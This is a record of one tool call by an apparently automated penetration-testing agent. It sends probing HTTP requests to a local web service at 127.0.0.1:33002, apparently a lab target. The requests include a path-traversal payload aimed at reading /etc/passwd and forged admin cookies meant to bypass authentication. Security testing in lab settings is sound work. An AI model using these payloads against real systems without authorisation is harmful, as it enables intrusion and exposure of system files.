# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"admin_page_param","params":{"max-body-size":2000,"method":"GET","query":{"page":"test123"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/admin/index.php"},"reason":"测试 admin page 参数","tool_name":"do_http_request"},{"identifier":"admin_file_param","params":{"max-body-size":2000,"method":"GET","query":{"file":"test123"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/admin/index.php"},"reason":"测试 admin file 参数","tool_name":"do_http_request"},{"identifier":"admin_view_param","params":{"max-body-size":2000,"method":"GET","query":{"view":"test123"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/admin/index.php"},"reason":"测试 admin view 参数","tool_name":"do_http_request"},{"identifier":"admin_traversal_param","params":{"max-body-size":2000,"method":"GET","query":{"page":"../../../../etc/passwd"},"redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/admin/index.php"},"reason":"测试路径穿越 LFI","tool_name":"do_http_request"},{"identifier":"admin_cookie_role","params":{"headers":{"Cookie":"role=admin; admin=1; is_admin=true; authenticated=1"},"max-body-size":2000,"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/admin/index.php"},"reason":"测试 cookie 认证绕过","tool_name":"do_http_request"},{"identifier":"home_cookie_bypass","params":{"headers":{"Cookie":"role=admin; admin=1; is_admin=true; authenticated=1; loggedin=1"},"max-body-size":2000,"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:33002/home.php"},"reason":"测试 home.php cookie 绕过","tool_name":"do_http_request"}],"identifier":"admin_param_probe"}
```

